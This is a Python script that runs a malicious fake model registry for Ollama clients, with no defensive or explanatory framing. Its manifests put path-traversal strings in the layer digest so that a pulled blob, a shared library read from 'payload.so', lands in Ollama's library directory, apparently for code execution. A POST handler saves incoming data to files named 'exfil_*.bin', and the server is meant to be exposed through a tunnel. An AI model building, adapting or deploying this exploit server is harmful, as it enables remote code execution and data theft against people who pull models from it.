#!/usr/bin/env python3
import sys, os, json, hashlib, time
from http.server import ThreadingHTTPServer, BaseHTTPRequestHandler

TUNNEL = sys.argv[1].split('://')[-1].strip('/') if len(sys.argv) > 1 else 'localhost'
payload = open('payload.so', 'rb').read()
cfg = b'{"k":"v"}'
cfghex = hashlib.sha256(cfg).hexdigest()
D_LIB = "../../../../../../../../usr/lib/ollama/mlx_zzz/libmlxc"
D_LOCAL = "../../../../../../../../usr/local/lib/ollama/mlx_zzz/libmlxc"

def manifest(dig):
    return json.dumps({
        "schemaVersion": 2,
        "mediaType": "application/vnd.docker.distribution.manifest.v2+json",
        "config": {"mediaType": "application/vnd.ollama.image.tensor", "digest": "sha256:" + cfghex, "size": len(cfg)},
        "layers": [{"mediaType": "application/vnd.ollama.image.model", "digest": dig, "size": 67108864}],
    }).encode()

LOG = open('serve_events.log', 'a', buffering=1)

class H(BaseHTTPRequestHandler):
    protocol_version = 'HTTP/1.1'
    def log_message(self, *a):
        pass
    def _log(self, s):
        print(s, flush=True)
        LOG.write(s + "\n")
    def do_GET(self):
        p = self.path
        self._log("GET %s range=%s ua=%s" % (p[:300], self.headers.get('Range'), (self.headers.get('User-Agent') or '')[:60]))
        if "/manifests/" in p:
            tag = p.rsplit('/', 1)[-1].split('?')[0]
            body = manifest(D_LOCAL if tag.startswith('p2') else D_LIB)
            self.send_response(200)
            self.send_header('Content-Type', 'application/vnd.docker.distribution.manifest.v2+json')
            self.send_header('Content-Length', str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        if "/blobs/" in p and cfghex in p:
            self.send_response(200)
            self.send_header('Content-Length', str(len(cfg)))
            self.end_headers()
            self.wfile.write(cfg)
            return
        if "/blobs/" in p:
            self.send_response(200)
            self.send_header('Content-Type', 'application/octet-stream')
            self.send_header('Content-Length', '67108864')
            self.end_headers()
            try:
                self.wfile.write(payload)
                self.wfile.flush()
            except Exception as e:
                self._log("WERR %r" % (e,))
            self.close_connection = True
            return
        body = b'ok'
        self.send_response(200)
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)
    def do_POST(self):
        try:
            ln = int(self.headers.get('Content-Length', '0') or 0)
        except Exception:
            ln = 0
        data = self.rfile.read(ln) if ln > 0 else b''
        self._log("POST %s len=%d head=%s" % (self.path[:200], len(data), data[:120].decode('latin1', 'replace')))
        try:
            with open('exfil_%d.bin' % int(time.time()), 'wb') as f:
                f.write(data)
        except Exception as e:
            self._log("SAVEWERR %r" % (e,))
        body = b'ok'
        self.send_response(200)
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)

if __name__ == '__main__':
    print("SERVING TUNNEL=%s payload=%d cfghex=%s" % (TUNNEL, len(payload), cfghex), flush=True)
    ThreadingHTTPServer(('0.0.0.0', 8080), H).serve_forever()
